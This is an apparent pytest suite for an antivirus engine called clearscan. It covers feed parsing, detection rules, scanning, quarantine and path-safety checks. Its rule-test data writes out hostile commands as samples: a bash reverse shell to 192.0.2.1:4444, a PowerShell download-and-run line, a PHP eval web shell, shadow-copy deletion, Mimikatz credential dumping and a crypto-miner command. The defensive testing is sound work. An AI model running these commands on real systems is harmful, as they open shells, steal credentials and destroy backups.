"""Engine tests. They use harmless data only and stay inside pytest's temp folder."""

from __future__ import annotations

import hashlib
import io
import json
import os
import subprocess
import sys
import threading
import zipfile
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from clearscan import hashdb, paths, quarantine, testfiles  # noqa: E402
from clearscan.cache import ScanCache  # noqa: E402
from clearscan.hashdb import FeedError, HashDatabase, parse_feed  # noqa: E402
from clearscan.history import History  # noqa: E402
from clearscan.quarantine import ActionError, Vault  # noqa: E402
from clearscan.rules import RuleHit, RuleSet  # noqa: E402
from clearscan.scanner import Detector, ScanJob, Stopped  # noqa: E402
from clearscan.signatures import Signature  # noqa: E402
from clearscan.whitelist import Whitelist  # noqa: E402

ROOT = Path(__file__).resolve().parent.parent
A, B = "a" * 64, "b" * 64


def sha(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


@pytest.fixture(scope="session")
def rules():
    return RuleSet(ROOT / "data" / "rules")


@pytest.fixture
def detector(tmp_path, rules):
    state = tmp_path / "state"
    state.mkdir()
    db = HashDatabase(state / "h.db", ROOT / "data" / "starter_hashes.csv")
    yield Detector(db, rules, Whitelist(state / "w.json"))
    db.close()


@pytest.fixture
def folder(tmp_path):
    f = tmp_path / "files"
    f.mkdir()
    return f


def scan(detector, *targets, skip=()):
    job = ScanJob(detector, [str(t) for t in targets], skip_folders=skip)
    job.start()
    assert job.wait(60)
    result = job.progress()
    assert result.error == ""
    return result, job.take_threats()


# ------------------------------------------------------------------ hash lists


def test_reads_malwarebazaar_csv():
    feed = (
        "# MalwareBazaar recent malware samples\n"
        '# "first_seen_utc","sha256_hash","md5_hash","file_name","signature"\n'
        f'"2026-12-01 10:00:00", "{A}", "{"c" * 32}", "x, y.exe", "AgentTesla"\n'
        f'"2026-12-01 10:00:00", "{B}", "{"c" * 32}", "z.exe", "n/a"\n'
    )
    assert parse_feed(feed.encode()) == [(A, "AgentTesla"), (B, hashdb.UNNAMED)]


@pytest.mark.parametrize(
    "feed",
    [
        f"sha256,name\n{A},Bad\n",
        f"{A} Bad\n",
        json.dumps([{"sha256": A, "name": "Bad"}]),
        json.dumps({A: "Bad"}),
        json.dumps({"query_status": "ok", "data": [{"sha256_hash": A.upper(), "signature": "Bad"}]}),
    ],
)
def test_reads_other_formats_plain_and_zipped(feed):
    assert parse_feed(feed.encode()) == [(A, "Bad")]
    packed = io.BytesIO()
    with zipfile.ZipFile(packed, "w") as z:
        z.writestr("feed.txt", feed)
    assert parse_feed(packed.getvalue()) == [(A, "Bad")]


@pytest.mark.parametrize("bad", [b"", b"hello", b"{broken", b'{"status":401}', b"PK\x03\x04junk"])
def test_rejects_files_without_hashes(bad):
    with pytest.raises(FeedError):
        parse_feed(bad)


def test_empty_file_hash_is_never_stored(detector):
    assert detector.hashes.add([(hashdb.EMPTY_FILE, "oops"), (A, "x"), (A, "x")], "t") == 1
    assert detector.hashes.lookup(hashdb.EMPTY_FILE) is None


def test_bad_key_never_reaches_the_network(monkeypatch):
    monkeypatch.setattr(hashdb, "_request", lambda r: pytest.fail("network used"))
    with pytest.raises(FeedError):
        hashdb.download_recent("../../etc")


def test_update_falls_back_to_query(monkeypatch):
    calls = []

    def fake(request):
        calls.append(request.full_url)
        if "exports" in request.full_url:
            raise FeedError("down")
        assert request.get_header("Auth-key") == "k" * 40
        return json.dumps({"data": [{"sha256_hash": A, "signature": "Bad"}]}).encode()

    monkeypatch.setattr(hashdb, "_request", fake)
    assert hashdb.download_recent("k" * 40) == [(A, "Bad")]
    assert len(calls) == 2


# ----------------------------------------------------------------------- rules

ENC = "QQ" * 30
HITS = {
    "EICAR_Test_File": ("x.txt", testfiles.eicar()),
    "Disguised_Double_Extension": ("Invoice.PDF   .exe", b"x"),
    "Disguised_Reversed_Name": ("photo\u202egpj.exe", b"x"),
    "PowerShell_Hidden_Encoded": ("a.bat", f"powershell.exe -w hidden -enc {ENC}".encode()),
    "PowerShell_Download_And_Run": (
        "a.ps1",
        b"powershell -ep bypass; IEX (New-Object Net.WebClient).DownloadString('http://x.test')",
    ),
    "Script_Obfuscated_Dropper": (
        "a.js",
        b"var s=new ActiveXObject('WScript.Shell'),h='MSXML2.XMLHTTP';eval(x)",
    ),
    "Script_Embedded_Program": ("a.ps1", b"[Convert]::FromBase64String('TVqQAAMAAAAEAAAA//8')"),
    "Script_Reverse_Shell": ("a.sh", b"bash -i >& /dev/tcp/192.0.2.1/4444 0>&1"),
    "Office_Macro_Autorun": ("a.doc", b"\xd0\xcf\x11\xe0....AutoOpen....WScript.Shell"),
    "Web_Shell_PHP": ("a.php", b"<?php eval(base64_decode($_POST['x'])); ?>"),
    "Ransomware_Destroys_Backups": (
        "a.cmd",
        b"vssadmin delete shadows /all\r\nwbadmin delete catalog -quiet",
    ),
    "Ransom_Note": ("a.txt", testfiles.FILES["4 sample ransom note.txt"][0]),
    "Password_Stealer_Mimikatz": ("a.ps1", b"Invoke-Mimikatz; sekurlsa::logonpasswords"),
    "Crypto_Miner": ("a.bat", b"xmrig.exe -o stratum+tcp://pool.test --donate-level 1"),
}


@pytest.mark.parametrize("rule", HITS)
def test_rule_detects(rules, rule):
    name, data = HITS[rule]
    assert rule in [h.rule for h in rules.match(data, os.path.join("C:\\x", name))]


@pytest.mark.parametrize(
    ("name", "data"),
    [
        ("report.pdf", b"%PDF-1.7"),
        ("report.pdf.lnk", b"L\0\0\0"),
        ("archive.tar.gz", b"\x1f\x8b"),
        ("setup.ps1", b"Invoke-WebRequest https://example.com -OutFile x.zip"),
        ("notes.txt", b"Article: vssadmin delete shadows, wbadmin delete catalog, mimikatz"),
        ("about.txt", testfiles.eicar()[10:]),
        ("app.js", b"const x = eval('1+1'); fetch('/api')"),
    ],
)
def test_ordinary_files_are_not_flagged(rules, name, data):
    assert rules.match(data, os.path.join("C:\\x", name)) == []


@pytest.mark.skipif(sys.platform != "win32", reason="Windows file")
def test_windows_activation_script_is_not_flagged(rules):
    script = Path(os.environ["SystemRoot"], "System32", "slmgr.vbs")
    assert rules.match(script.read_bytes(), str(script)) == []


def test_broken_custom_rule_is_reported_and_skipped(tmp_path, rules):
    (tmp_path / "bad.yar").write_text("rule {", encoding="utf-8")
    (tmp_path / "mine.yar").write_text('rule Mine { strings: $a="zz9" condition: $a }', "utf-8")
    mixed = RuleSet(ROOT / "data" / "rules", tmp_path)
    assert mixed.count == rules.count + 1
    assert len(mixed.problems) == 1 and "bad.yar" in mixed.problems[0]


# -------------------------------------------------------------------- scanning


def test_scan_finds_test_files_and_spares_clean_one(detector, folder):
    for name, (data, _) in testfiles.FILES.items():
        if "eicar" not in name:  # a resident antivirus would remove it mid-test
            (folder / name).write_bytes(data)
    result, threats = scan(detector, folder)
    expected = {n for n, (_, bad) in testfiles.FILES.items() if bad and "eicar" not in n}
    assert {t.name for t in threats} == expected
    assert result.done == result.found == result.scanned == 5
    assert result.threats == 4


def test_eicar_is_caught_by_hash_and_rule(detector):
    data = testfiles.eicar()
    assert len(data) == 68
    threat = detector.judge("C:\\x\\e.txt", sha(data), len(data), data)
    assert "Hash list" in threat.matched and "EICAR_Test_File" in threat.matched
    assert threat.severity == "High"


def test_overlapping_targets_are_scanned_once(detector, folder):
    sub = folder / "sub"
    sub.mkdir()
    (sub / "a.txt").write_bytes(b"1")
    (folder / "sub2.txt").write_bytes(b"2")
    result, _ = scan(detector, sub, folder, folder)
    assert result.found == 2


def test_unicode_long_paths_and_empty_files(detector, folder):
    deep = folder
    for _ in range(6):
        deep = deep / ("ünïcode-文件夹-" + "x" * 45)
    os.makedirs(paths.io_path(deep))
    with open(paths.io_path(deep / "2 known.txt"), "wb") as f:
        f.write(testfiles.KNOWN_HASH_SAMPLE)
    (folder / "empty.txt").write_bytes(b"")
    result, threats = scan(detector, folder)
    assert result.scanned == 2 and result.unreadable == 0
    assert len(threats) == 1 and len(threats[0].path) > 260
    vault = Vault(folder.parent / "vault")
    item = vault.add(threats[0].path, threats[0].sha256, "t")
    assert not os.path.exists(paths.io_path(threats[0].path))
    vault.restore(item)
    assert os.path.exists(paths.io_path(threats[0].path))


@pytest.mark.skipif(sys.platform != "win32", reason="junctions are a Windows feature")
def test_junctions_are_not_followed(detector, folder, tmp_path):
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "x.pdf.exe").write_bytes(b"x")
    subprocess.run(
        ["cmd", "/c", "mklink", "/J", str(folder / "loop"), str(outside)],
        check=True,
        capture_output=True,
    )
    result, threats = scan(detector, folder)
    assert result.found == 0 and threats == []


def test_locked_file_is_counted_not_fatal(detector, folder, monkeypatch):
    (folder / "a.txt").write_bytes(b"1")
    (folder / "b.txt").write_bytes(b"2")
    real = detector.check

    def check(path, size, stop):
        if path.endswith("a.txt"):
            raise PermissionError(13, "in use")
        return real(path, size)

    monkeypatch.setattr(detector, "check", check)
    result, _ = scan(detector, folder)
    assert (result.unreadable, result.scanned, result.done) == (1, 1, 2)


@pytest.mark.skipif(sys.platform != "win32", reason="Windows attributes")
def test_windows_system_files_are_not_mistaken_for_cloud_files(detector):
    folder = os.path.join(os.environ["SystemRoot"], "System32", "drivers")
    result, _ = scan(detector, folder)
    assert result.scanned > 100 and result.cloud_only == 0


def test_cancel_stops_quickly(detector, folder, monkeypatch):
    for i in range(300):
        (folder / f"{i}.txt").write_bytes(b"x")
    started, release = threading.Event(), threading.Event()

    def slow(path, size, stop):
        started.set()
        release.wait(5)
        return "scanned", None

    monkeypatch.setattr(detector, "check", slow)
    job = ScanJob(detector, [str(folder)], skip_folders=())
    job.start()
    assert started.wait(5)
    job.cancel()
    release.set()
    assert job.wait(5)
    assert job.progress().cancelled and job.progress().scanned < 300


# ------------------------------------------- archives, signatures, cache


def zipped(**files: bytes) -> bytes:
    packed = io.BytesIO()
    with zipfile.ZipFile(packed, "w") as z:
        for name, data in files.items():
            z.writestr(name.replace("__", "."), data)
    return packed.getvalue()


def test_threat_inside_archive_names_the_part(detector, folder):
    (folder / "a.zip").write_bytes(zipped(ok__txt=b"fine", bad__txt=testfiles.KNOWN_HASH_SAMPLE))
    (folder / "b.zip").write_bytes(zipped(inner__zip=zipped(run__pdf__exe=b"x")))
    (folder / "c.zip").write_bytes(zipped(ok__txt=b"fine"))
    _, threats = scan(detector, folder)
    found = {t.name: t for t in threats}
    assert set(found) == {"a.zip", "b.zip"}
    assert found["a.zip"].inside == "bad.txt" and "Known malware" in found["a.zip"].title
    assert "run.pdf.exe" in found["b.zip"].inside
    assert found["b.zip"].sha256 == sha((folder / "b.zip").read_bytes())


def test_damaged_archive_is_reported_as_not_fully_checked(detector, folder):
    whole = zipped(a__txt=b"fine" * 500, b__txt=b"fine" * 500)
    (folder / "cut.zip").write_bytes(whole[: len(whole) // 2])
    result, threats = scan(detector, folder)
    assert threats == [] and result.locked == 1 and result.checked == 1


@pytest.fixture
def cached(detector, tmp_path):
    detector.cache = ScanCache(tmp_path / "state" / "cache.db")
    detector.lists_changed("1")
    yield detector
    detector.cache.close()


@pytest.mark.skipif(sys.platform != "win32", reason="needs NTFS change times")
def test_unchanged_files_are_skipped_until_something_changes(cached, folder):
    for i in range(5):
        (folder / f"{i}.txt").write_bytes(b"x")
    (folder / "bad.pdf.exe").write_bytes(b"x")
    assert scan(cached, folder)[0].scanned == 6
    result, threats = scan(cached, folder)
    assert (result.unchanged, result.scanned, len(threats)) == (5, 1, 1)  # threats never cached

    before = os.stat(folder / "0.txt")
    (folder / "0.txt").write_bytes(b"y")
    os.utime(folder / "0.txt", ns=(before.st_atime_ns, before.st_mtime_ns))  # hide the change
    cached.hashes.add([(sha(b"y"), "Sneaky")], "t")
    result, threats = scan(cached, folder)
    assert {t.title for t in threats} >= {"Known malware: Sneaky"}

    cached.lists_changed("2")
    assert scan(cached, folder)[0].unchanged == 0


def test_excluded_file_is_not_remembered_as_clean(cached, folder):
    (folder / "x.pdf.exe").write_bytes(b"x")
    cached.whitelist.add("hash", sha(b"x"), "x")
    assert scan(cached, folder)[0].ignored == 1
    cached.whitelist.remove("hash", sha(b"x"))
    assert scan(cached, folder)[0].threats == 1


@pytest.mark.parametrize(
    ("status", "expected"), [("valid", "Medium"), ("invalid", "High"), ("unsigned", "High")]
)
def test_genuine_signature_softens_findings(detector, monkeypatch, status, expected):
    hits = [
        RuleHit("Mine", "t1", "d1", "High", source="community"),
        RuleHit("Needs_Unsigned", "t2", "d2", "High", unless_signed=True),
    ]
    monkeypatch.setattr(detector.rules.__class__, "match", lambda *a: hits)
    monkeypatch.setattr(
        "clearscan.scanner.signatures.check", lambda p: Signature(status, "Example Ltd")
    )
    threat = detector.judge("C:\\x\\a.exe", "0" * 64, 1, b"x")
    assert threat.severity == expected
    assert ("Needs_Unsigned" in threat.matched) == (status != "valid")
    assert ("Example Ltd" in threat.explanation) == (status == "valid")


def test_listed_hash_wins_over_signature(detector, monkeypatch):
    monkeypatch.setattr("clearscan.scanner.signatures.check", lambda p: Signature("valid", "X"))
    detector.hashes.add([(A, "Bad")], "t")
    assert detector.judge("C:\\x\\a.exe", A, 1, b"MZ").severity == "High"


def test_origin_is_shown_for_startup_programs(detector, folder):
    file = folder / "x.pdf.exe"
    file.write_bytes(b"x")
    job = ScanJob(detector, [str(file)], skip_folders=(), origins={paths.norm(file): "Running now"})
    job.start()
    assert job.wait(20)
    assert job.take_threats()[0].where == "Running now"


# ------------------------------------------------------------------- whitelist


def test_whitelist_by_file_folder_and_hash(detector, folder):
    sub = folder / "Sub"
    sub.mkdir()
    for f in (folder / "a.pdf.exe", folder / "b.pdf.exe", sub / "c.pdf.exe", folder / "d.pdf.exe"):
        f.write_bytes(f.name.encode())
    wl = detector.whitelist
    wl.add("file", str(folder / "a.pdf.exe").upper() if os.name == "nt" else str(folder / "a.pdf.exe"))
    wl.add("folder", str(sub))
    wl.add("hash", sha(b"b.pdf.exe"), "b")
    _, threats = scan(detector, folder)
    assert [t.name for t in threats] == ["d.pdf.exe"]
    assert Whitelist(wl._path).entries() == wl.entries()
    wl.remove("hash", sha(b"b.pdf.exe"))
    assert len(scan(detector, folder)[1]) == 2


def test_folder_exclusion_does_not_cover_similar_names(tmp_path):
    wl = Whitelist(tmp_path / "w.json")
    wl.add("folder", str(tmp_path / "safe"))
    assert wl.ignores_path(str(tmp_path / "safe" / "x"))
    assert not wl.ignores_path(str(tmp_path / "safe-not" / "x"))


# ------------------------------------------------------- quarantine and delete


@pytest.mark.parametrize("size", [0, 1, quarantine.CHUNK, quarantine.CHUNK * 2 + 7])
def test_quarantine_round_trip(tmp_path, folder, size):
    data = os.urandom(size)
    file = folder / "bad.bin"
    file.write_bytes(data)
    vault = Vault(tmp_path / "vault")
    item = vault.add(str(file), sha(data), "Test")
    assert not file.exists()
    if size > 64:
        assert data[:64] not in (vault.folder / f"{item.id}.vault").read_bytes()
    again = Vault(tmp_path / "vault")  # as after restarting the app
    assert again.items() == [item] and item.size == size
    assert again.restore(item) == str(file)
    assert file.read_bytes() == data and again.items() == []


def test_restore_never_overwrites(tmp_path, folder):
    file = folder / "a.txt"
    file.write_bytes(b"old")
    vault = Vault(tmp_path / "vault")
    item = vault.add(str(file), sha(b"old"), "Test")
    file.write_bytes(b"new")
    restored = Path(vault.restore(item))
    assert restored.name == "a (restored).txt"
    assert file.read_bytes() == b"new" and restored.read_bytes() == b"old"


@pytest.mark.parametrize("damage", ["flip", "truncate"])
def test_damaged_vault_is_rejected(tmp_path, folder, damage):
    data = os.urandom(quarantine.CHUNK * 2)
    file = folder / "a.bin"
    file.write_bytes(data)
    vault = Vault(tmp_path / "vault")
    item = vault.add(str(file), sha(data), "Test")
    sealed = vault.folder / f"{item.id}.vault"
    raw = bytearray(sealed.read_bytes())
    if damage == "flip":
        raw[100] ^= 1
    else:
        del raw[16 + 4 + quarantine.CHUNK + 16 :]  # exactly one whole chunk left
    sealed.write_bytes(raw)
    with pytest.raises(ActionError):
        vault.restore(item)
    assert list(folder.iterdir()) == []


def test_changed_file_is_left_alone(tmp_path, folder):
    file = folder / "a.txt"
    file.write_bytes(b"now something else")
    vault = Vault(tmp_path / "vault")
    with pytest.raises(ActionError, match="changed"):
        vault.add(str(file), sha(b"scanned"), "Test")
    with pytest.raises(ActionError, match="changed"):
        quarantine.delete_permanently(str(file), sha(b"scanned"))
    assert file.exists() and vault.items() == []
    assert [p.name for p in vault.folder.iterdir()] == ["vault.key"]


def test_delete_handles_read_only_and_missing(folder):
    file = folder / "a.txt"
    file.write_bytes(b"x")
    os.chmod(file, 0o444)
    quarantine.delete_permanently(str(file), sha(b"x"))
    assert not file.exists()
    with pytest.raises(ActionError, match="no longer there"):
        quarantine.delete_permanently(str(file), sha(b"x"))


@pytest.mark.skipif(sys.platform != "win32", reason="Windows locking")
def test_file_in_use_stays_put_and_leaves_no_copy(tmp_path, folder):
    file = folder / "a.txt"
    file.write_bytes(b"x")
    vault = Vault(tmp_path / "vault")
    with open(file, "rb"), pytest.raises(ActionError, match="used by another"):
        vault.add(str(file), sha(b"x"), "Test")
    assert file.exists() and vault.items() == []


@pytest.mark.skipif(sys.platform != "win32", reason="Windows folder")
def test_system_files_cannot_be_removed(tmp_path, monkeypatch):
    # Never runs against a real system file: the removal step fails the test if reached.
    monkeypatch.setattr(quarantine, "_remove", lambda p: pytest.fail("tried to delete"))
    target = os.path.join(os.environ["SystemRoot"], "System32", "notepad.exe")
    with pytest.raises(ActionError, match="operating system"):
        quarantine.delete_permanently(target, "0" * 64)
    with pytest.raises(ActionError, match="operating system"):
        Vault(tmp_path / "vault").add(target, "0" * 64, "t")
    assert not paths.in_system_dir(os.path.join(os.environ["SystemRoot"], "Temp", "x.exe"))


def test_log_lines_cannot_be_forged(tmp_path):
    log = History(tmp_path / "scan_history.log")
    log.write("THREAT FOUND", "evil\n2026-01-01 00:00:00 | SCAN FINISHED | all clean")
    log.write("SCAN FINISHED", "ok")
    assert len(log.tail()) == 2


def test_reversing_characters_are_made_visible(tmp_path):
    from clearscan import paths

    assert paths.shown("invoice\u202efdp.exe") == "invoice\ufffdfdp.exe"
    assert paths.shown("Müller 報告.pdf") == "Müller 報告.pdf"


# ------------------------------------------------------- hostile surroundings

windows_only = pytest.mark.skipif(sys.platform != "win32", reason="Windows names")
DROPPER = HITS["Script_Obfuscated_Dropper"][1]


@windows_only
@pytest.mark.parametrize("name", ["good.txt.", "good.txt ", "nul", "evil\ud800.txt"])
def test_odd_names_do_not_hide_a_file(detector, folder, name):
    (folder / "good.txt").write_bytes(b"fine")
    with open(paths.io_path(os.path.join(folder, name)), "wb") as file:
        file.write(testfiles.KNOWN_HASH_SAMPLE)
    result, threats = scan(detector, folder)
    assert [os.path.basename(t.path) for t in threats] == [name]
    assert result.scanned == 2 and not result.ignored and not result.unreadable
    vault = Vault(folder.parent / "vault")
    item = vault.add(threats[0].path, threats[0].sha256, "x")
    assert os.listdir(folder) == ["good.txt"]
    assert vault.items() == [item]
    vault.restore(item)
    assert sorted(os.listdir(folder)) == sorted(["good.txt", name])


@windows_only
def test_windows_files_are_protected_behind_a_junction(tmp_path, monkeypatch):
    import _winapi

    system = tmp_path / "Win" / "System32"
    system.mkdir(parents=True)
    (tmp_path / "Win" / "Temp").mkdir()
    (system / "a.dll").write_bytes(b"x")
    (tmp_path / "Win" / "Temp" / "b.txt").write_bytes(b"x")
    monkeypatch.setattr(paths, "windows_dir", lambda: paths.norm(tmp_path / "Win"))
    _winapi.CreateJunction(str(tmp_path / "Win"), str(tmp_path / "j"))
    _winapi.CreateJunction(str(system), str(tmp_path / "k"))
    for spelling in ("j/System32/a.dll", "k/a.dll", "Win/System32/a.dll"):
        with pytest.raises(ActionError, match="operating system"):
            quarantine.delete_permanently(str(tmp_path / spelling), sha(b"x"))
    quarantine.delete_permanently(str(tmp_path / "j/Temp/b.txt"), sha(b"x"))
    assert (system / "a.dll").exists()


@pytest.mark.parametrize("name", ["a.js", "/Windows/a.js", "C:/Windows/a.js", "a.js.", "a.js/",
                                  "../" * 17 + "Windows/a.js"])
def test_names_in_an_archive_cannot_switch_rules_off(detector, folder, name):
    (folder / "x.zip").write_bytes(zipped(**{name: DROPPER}))
    _, threats = scan(detector, folder)
    assert len(threats) == 1


def test_claimed_signature_in_an_archive_only_softens_the_finding(detector, folder):
    from test_rules import minimal_exe

    (folder / "x.zip").write_bytes(zipped(svchost__exe=minimal_exe(1024)))
    (folder / "y.zip").write_bytes(zipped(svchost__exe=minimal_exe(0)))
    _, threats = scan(detector, folder)
    found = {t.name: t for t in threats}
    assert found["x.zip"].severity == "Medium" and "cannot be verified" in found["x.zip"].explanation
    assert found["y.zip"].severity == "High"


def test_half_checked_signed_file_is_not_clean(detector, folder, monkeypatch):
    from clearscan import signatures
    from clearscan.rules import Hits

    (folder / "a.exe").write_bytes(b"MZ")
    hit = RuleHit("r", "t", "d", "High", unless_signed=True)
    monkeypatch.setattr(signatures, "check", lambda path: Signature("valid", "ACME"))
    monkeypatch.setattr(detector.rules, "match", lambda *a: Hits([hit], complete=False))
    assert scan(detector, folder)[0].unreadable == 1
    monkeypatch.setattr(detector.rules, "match", lambda *a: Hits([hit]))
    assert scan(detector, folder)[0].scanned == 1


def test_stop_works_in_the_middle_of_an_archive(detector, folder):
    (folder / "a.zip").write_bytes(zipped(a=b"1", b=b"2", c=b"3"))
    asked = []

    def stop():
        asked.append(1)
        return len(asked) == 2

    with pytest.raises(Stopped):
        detector.examine(str(folder / "a.zip"), stop)
    assert len(asked) == 2


def test_damaged_files_do_not_keep_clearscan_from_starting(tmp_path):
    file = tmp_path / "h.db"
    file.write_bytes(b"not a database " * 1000)
    db = HashDatabase(file, ROOT / "data" / "starter_hashes.csv")
    assert db.count() and db.problem and (tmp_path / "h.damaged").exists()
    db.close()
    vault = Vault(tmp_path / "v")
    (tmp_path / "v" / "vault.key").write_bytes(b"")
    (tmp_path / "bad.txt").write_bytes(b"x")
    assert vault.problem == ""
    vault = Vault(tmp_path / "v")
    item = vault.add(str(tmp_path / "bad.txt"), sha(b"x"), "t")
    vault.restore(item)
    assert (tmp_path / "bad.txt").read_bytes() == b"x"


def test_failed_quarantine_leaves_nothing_behind(tmp_path, monkeypatch):
    vault = Vault(tmp_path / "v")
    (tmp_path / "bad.txt").write_bytes(b"x")
    monkeypatch.setattr(quarantine, "write_json", lambda *a: 1 / 0)
    with pytest.raises(ZeroDivisionError):
        vault.add(str(tmp_path / "bad.txt"), sha(b"x"), "t")
    assert os.listdir(tmp_path / "v") == ["vault.key"] and (tmp_path / "bad.txt").exists()


def test_log_that_cannot_be_written_stops_nothing(tmp_path):
    History(tmp_path / "missing" / "log.txt").write("THREAT FOUND", "x")
